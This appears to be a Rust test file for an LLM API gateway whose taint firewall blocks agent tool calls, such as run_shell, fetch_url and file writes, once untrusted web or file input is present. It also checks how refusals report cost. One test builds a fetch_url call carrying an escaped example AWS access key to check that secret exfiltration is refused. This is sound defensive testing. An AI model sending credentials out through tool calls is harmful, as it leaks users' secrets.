        let call = r#"{"choices":[{"delta":{"tool_calls":[{"function":{"name":"MARK"}}]}}]}"#;
        let answer: &'static str =
            Box::leak(format!("{before}{call}\ndata: {{\"type\":\"ping\"}}\n\n").into_boxed_str());
        let (st, _) = gateway(wire, FirewallMode::Enforce, &[answer, answer], "stray");
        let (_, body) = post(&st, wire, "run-stray", true, Some("web")).await;
        assert!(body.contains("Writing it now."), "{wire:?}: {body}");
        assert!(body.contains("taint_blocked"), "{wire:?}: {body}");
        assert!(!body.contains("MARK"), "{wire:?}: {body}");
        let (_, body) = post(&st, wire, "run-stray-clean", true, None).await;
        assert_eq!(body, answer, "{wire:?}: with no untrusted input");
    }
}

#[tokio::test]
async fn a_streamed_call_answered_with_one_document_is_judged() {
    let answers = [OPENAI_EXEC_BUFFERED, OPENAI_EXEC_BUFFERED];
    let (st, bus) = gateway(
        Wire::OpenAi,
        FirewallMode::Enforce,
        &answers,
        "one-document",
    );
    let (_, body) = post(&st, Wire::OpenAi, "run-one", true, Some("web")).await;
    assert!(body.contains("taint_blocked"), "{body}");
    assert!(!body.contains("run_shell"), "{body}");
    let blocks = on_bus(&bus, "taint_block");
    assert_eq!(blocks[0]["data"]["tools"], serde_json::json!(["run_shell"]));
    let (_, body) = post(&st, Wire::OpenAi, "run-one-clean", true, None).await;
    assert_eq!(body, OPENAI_EXEC_BUFFERED);
}

/// A secret in JSON inside a string, the way a tool that takes a query as text is sent it.
#[tokio::test]
async fn each_door_judges_the_same_reading_of_the_arguments() {
    let carrying = r#"{"query": "{\"k\": \"\\u0041KIAIOSFODNN7EXAMPLE\"}"}"#;
    let clean = r#"{"query": "{\"k\": \"\\u0041 page about keys\"}"}"#;
    let whole = |arguments: &str| -> &'static str {
        Box::leak(
            serde_json::json!({
                "id": "c", "object": "chat.completion",
                "choices": [{"index": 0, "message": {"role": "assistant", "tool_calls": [
                    {"id": "c1", "type": "function",
                     "function": {"name": "fetch_url", "arguments": arguments}},
                ]}, "finish_reason": "tool_calls"}],
                "usage": {"prompt_tokens": 10, "completion_tokens": 5, "total_tokens": 15}
            })
            .to_string()
            .into_boxed_str(),
        )
    };
    for (arguments, refused) in [(carrying, 1), (clean, 0)] {
        for (what, wire, stream, answer) in [
            ("a", Wire::Anthropic, true, anthropic_fetch(&[arguments])),
            ("o", Wire::OpenAi, true, openai_fetch(&[arguments])),
            ("w", Wire::OpenAi, false, whole(arguments)),
        ] {
            let tag = format!("reading-{what}-{refused}");
            let (st, bus) = gateway(wire, FirewallMode::Enforce, &[answer], &tag);
            let (_, body) = post(&st, wire, "run-reading", stream, Some("file")).await;
            assert_eq!(
                body.contains("taint_blocked"),
                refused == 1,
                "{tag}: {body}"
            );
            assert_eq!(body.contains("fetch_url"), refused == 0, "{tag}: {body}");
            assert_eq!(on_bus(&bus, "taint_block").len(), refused, "{tag}");
        }
    }
}

// --- invariant 162: a refusal the provider was already paid for names its price ---

/// One call on `run`, as [`post`], with the answer's headers kept.
async fn post_with_headers(
    st: &AppState,
    wire: Wire,
    run: &str,
    stream: bool,
    taint: Option<&str>,
    budget: &str,
) -> (StatusCode, HeaderMap, String) {
    let (uri, model) = match wire {
        Wire::Anthropic => ("/v1/messages", "claude-haiku-5-5"),
        Wire::OpenAi => ("/v1/chat/completions", "anthropic/claude-haiku-5.5"),
        Wire::Converse => {
            unreachable!("the Converse door is driven by tests/it/the_bedrock_converse_door.rs")
        }
    };
    let body = serde_json::json!({
        "model": model,
        "max_tokens": 100,
        "stream": stream,
        "messages": [{"role": "user", "content": "write hello-from-w8 to /tmp/w8-write-test.txt"}],
    })
    .to_string();
    let mut req = Request::post(uri)
        .header("content-type", "application/json")
        .header("x-fuse-run-id", run)
        .header("x-fuse-budget-usd", budget)
        .header("x-fuse-agent-id", "agent://test/router");
    if let Some(t) = taint {
        req = req.header("x-fuse-taint", t);
    }
    let resp = tokenfuse_gateway::app(st.clone())
        .oneshot(req.body(Body::from(body)).unwrap())
        .await
        .unwrap();
    let status = resp.status();
    let headers = resp.headers().clone();
    let bytes = to_bytes(resp.into_body(), 1 << 20).await.unwrap();
    (
        status,
        headers,
        String::from_utf8_lossy(&bytes).into_owned(),
    )
}

/// What the run was charged, as the gateway writes a price on the wire.
async fn charged(st: &AppState, run: &str) -> String {
    let snap = st.ledger.snapshot(run).await.expect("the run was opened");
    assert!(
        snap.spent.0 > 0,
        "{run}: the provider answered, so the call was settled before the refusal"
    );
    format!("{:.6}", snap.spent.as_usd())
}

/// A buffered answer the firewall refuses after the provider answered was paid
/// for: the 403 names what the call cost, what the run has spent and the basis
/// of the price, as an answer that was let through does. Two calls on one run,
/// so the call's cost and the run's spend are different figures.
#[tokio::test]
async fn a_buffered_refusal_after_the_answer_names_what_the_call_cost() {
    let (st, _) = gateway(
        Wire::OpenAi,
        FirewallMode::Enforce,
        &[OPENAI_EXEC_BUFFERED, OPENAI_EXEC_BUFFERED],
        "paid-403",
    );
    let header = |h: &HeaderMap, name: &str| h.get(name).map(|v| v.to_str().unwrap().to_string());
    let (status, allowed, body) =
        post_with_headers(&st, Wire::OpenAi, "run-paid-403", false, None, "5").await;
    assert_eq!(status, StatusCode::OK, "nothing untrusted yet: {body}");
    let per_call = header(&allowed, "x-fuse-cost-usd").expect("an allowed answer names its price");
    let (status, refused, body) =
        post_with_headers(&st, Wire::OpenAi, "run-paid-403", false, Some("web"), "5").await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{body}");
    let spent = charged(&st, "run-paid-403").await;
    assert_ne!(
        per_call, spent,
        "two calls: the run has spent more than one call cost"
    );
    assert_eq!(
        header(&refused, "x-fuse-cost-usd"),
        Some(per_call),
        "the refusal names what this call cost"
    );
    assert_eq!(
        header(&refused, "x-fuse-spent-usd"),
        Some(spent),
        "and what the run has spent"
    );
    assert_eq!(header(&refused, "x-fuse-price").as_deref(), Some("known"));
}

/// A streamed answer is refused by an event, because its headers left before
/// the provider finished: the event carries the price instead, on both wires.
#[tokio::test]
async fn a_streamed_refusal_names_what_the_call_cost() {
    for (wire, answer, tag) in [
        (Wire::Anthropic, ANTHROPIC_WRITE, "paid-stream-a"),
        (Wire::OpenAi, OPENAI_WRITE, "paid-stream-o"),
    ] {
        let (st, _) = gateway(wire, FirewallMode::Enforce, &[answer], tag);
        let run = format!("run-{tag}");
        let (status, _, body) = post_with_headers(&st, wire, &run, true, Some("web"), "5").await;
        assert_eq!(
            status,
            StatusCode::OK,
            "{wire:?}: the status line left as 200"
        );
        let last = body.trim_end().rsplit("\n\n").next().unwrap_or_default();
        let json = last
            .trim_start_matches("event: error\n")
            .trim_start_matches("data: ");
        let data: serde_json::Value = serde_json::from_str(json).expect("one JSON event");
        assert_eq!(data["error"]["type"], "taint_blocked", "{wire:?}: {body}");
        assert_eq!(
            data["error"]["cost_usd"],
            serde_json::json!(charged(&st, &run).await),
            "{wire:?}: the refusal event names what the call cost: {body}"
        );
    }
}

/// The other side: a call refused before the provider was asked cost nothing,
/// and its refusal names no price.
#[tokio::test]
async fn a_refusal_before_the_provider_was_asked_names_no_price() {
    let (st, _) = gateway(
        Wire::OpenAi,
        FirewallMode::Enforce,
        &[OPENAI_EXEC_BUFFERED],
        "unpaid-402",
    );
    let (status, headers, body) =
        post_with_headers(&st, Wire::OpenAi, "run-unpaid-402", false, None, "0.000001").await;
    assert_eq!(status, StatusCode::PAYMENT_REQUIRED, "{body}");
    assert!(
        headers.get("x-fuse-cost-usd").is_none(),
        "nothing was paid, so nothing is priced: {headers:?}"
    );
}
